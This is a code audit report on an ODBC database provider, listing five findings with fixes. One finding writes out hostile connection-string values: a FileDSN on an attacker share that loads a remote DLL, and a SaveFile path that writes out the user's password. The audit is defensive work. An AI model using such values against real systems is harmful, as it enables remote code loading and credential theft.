# Audit: Providers: ODBC catalogue, FFI and dialect, coverage pass (cycle 19)

Date: 2026-12-08. Severity: ALTA (high), MEDIA (medium), BASSA (low).

# Cycle 19 coverage audit: ODBC provider (catalog, ffi, lib, dialect, ddl, scripter)

Read completely: catalog.rs 1-280, 280-539; ffi.rs 1-399; lib.rs 1-275; dialect.rs 1-252; ddl.rs 1-53;
scripter.rs 1-37. Supporting reads: driver.rs 80-130, 240-275, 655-690, 1035-1047;
gogosql-data session.rs 95-110, 910-950, 2340-2380. Nothing left unread in the assigned files.

Earlier fixes checked and found correct: wide catalogue reads (`catalogue_rows`/`text::fetch`), SQLStatistics
field numbers (4, 6, 7, 8, 9, 10, 13) and SQL_INDEX_ALL/SQL_QUICK/SQL_TABLE_STAT values, unnamed foreign keys
split on KEY_SEQ restart, column search patterns filtered back to the exact table/schema, `string_attribute`
retry with byte/character conversion, secret masking via `is_secret_name`.

## Summary: 0 alta, 2 media, 3 bassa

### [MEDIA] Explorer, designer and detail catalogue reads ignore Stop and have no deadline
`crates/providers/odbc/src/catalog.rs:107-112, 141-146, 194-226`; `ffi.rs:234`; `driver.rs:90-99, 1035-1038`

Every catalogue statement of `OdbcCatalogReader` (`SQLTables`, `SQLColumns`, `SQLPrimaryKeys`,
`SQLStatistics`, `SQLForeignKeys`) is allocated with `odbc.native().preallocate()`, never through
`OdbcConnection::published_statement`, and no call is wrapped in `bounded`. `Session::with_reader_cancellable`
(session.rs:910-928) registers the driver's `cancel_handle`, but that only sends `SQLCancel` to the statement
published in `running`, which is `None` during these reads. No `SQL_ATTR_QUERY_TIMEOUT` is set either. The
cycle-14 fix ("ODBC catalogue calls honour Stop and the deadline") covered only the key/origin lookups of a
running query, not the catalog reader.
Scenario: expanding Tables on a remote ODBC source whose `SQLTables` blocks (metadata lock, slow link) hangs
the read for ever; Stop in the explorer does nothing, the session gate is held, and every other command on the
session waits `GATE_WAIT` then fails. A cancelled HY008 would also come back through `map_error`, not
`stopped`, so not as `Cancelled`.
Fix: give the catalogue functions one owner: an `OdbcConnection::catalogue_statement()` that allocates through
`published_statement` with a fixed catalogue timeout, and run each `CatalogReader` entry under `bounded`
(with the session's token, which `with_reader_cancellable` already has registered) so errors go through
`stopped`. `ffi::statistics` takes that statement instead of a `Connection`. Add a test with a fake hung call
or a live test in the ODBC area.

### [MEDIA] Imported-connection safety check misses FileDSN and SaveFile
`crates/providers/odbc/src/lib.rs:230-245`

`executable_parameters` flags a connection string only when `Driver` or `Setup` contains a path separator.
`FileDSN=<path>` makes the driver manager read a .dsn file whose own `Driver=` can name any library (on
Windows a UNC path such as `FileDSN=\\host\share\x.dsn` pointing at `Driver=\\host\share\evil.dll`), and
`SaveFile=<path>` makes the Windows driver manager write the complete connection string, password included,
to an arbitrary file. Both pass the check unflagged.
Scenario: a user imports a shared connections file whose ODBC entry is `FileDSN=\\attacker\s\a.dsn`;
connecting loads a remote DLL with no warning; or `SaveFile=C:\Users\Public\x.dsn` leaks the password typed
later.
Fix: treat `FileDSN` and `SaveFile` (case-insensitive, like `get`) as file-loading/-writing keys regardless of
separators, and also flag `Driver`/`Setup` values ending in a library extension (`.dll`, `.so`, `.dylib`); keep
the list in one constant with a unit test per key.

### [BASSA] SQLStatistics and SQLForeignKeys pass empty strings where SQLPrimaryKeys passes NULL
`crates/providers/odbc/src/catalog.rs:218, 222-225`; `ffi.rs:235-253`; `driver.rs:664-666`

For these non-pattern arguments the ODBC specification reads an empty string as "objects with no
catalogue/schema" and NULL as "any". `primary_key_columns` maps an empty catalog/schema to NULL, while
`ffi::statistics` and `into_foreign_keys_cursor("", "", "", &catalog, &schema, …)` send `""`. When
`current_catalog()` fails (unwrap_or_default, e.g. a driver answering HYC00) on a driver that does have
catalogues, the key is found but indexes and foreign keys come back empty.
Fix: one helper turning empty into "not given" used by all three calls (`sql_statistics` with a null pointer
and length 0 for an absent argument).

### [BASSA] Relation list sort allocates two strings per comparison
`crates/providers/odbc/src/catalog.rs:124`

`nodes.sort_by_key(|n| n.name.to_lowercase())` recomputes the key on every comparison: O(n log n) String
allocations, notable on sources with tens of thousands of tables.
Fix: `sort_by_cached_key`.

### [BASSA] `info_text` returns the terminator when the text exceeds the 4096-unit cap
`crates/providers/odbc/src/ffi.rs:138-144`

When the driver reports more than the buffer and the buffer has reached 4096 units, the function decodes
`buffer[..buffer.len()]`, which includes the NUL terminator the driver wrote in the last unit, so the
returned string ends with `\0`.
Fix: on truncation decode `buffer[..buffer.len() - 1]` (or stop at the first NUL).

## Resolution

All 5 fixed: every catalogue read runs through one owner with the query timeout, on a worker thread; Stop and the deadline send SQLCancel, and a driver that ignores it has its connection abandoned after a 2-second grace, with the session reconnecting at the next use (live test with a locked catalogue); FileDSN, SaveFile and library paths in Driver or Setup flagged on import; empty catalogue or schema passed as NULL; cached sort keys; info text without its terminator.
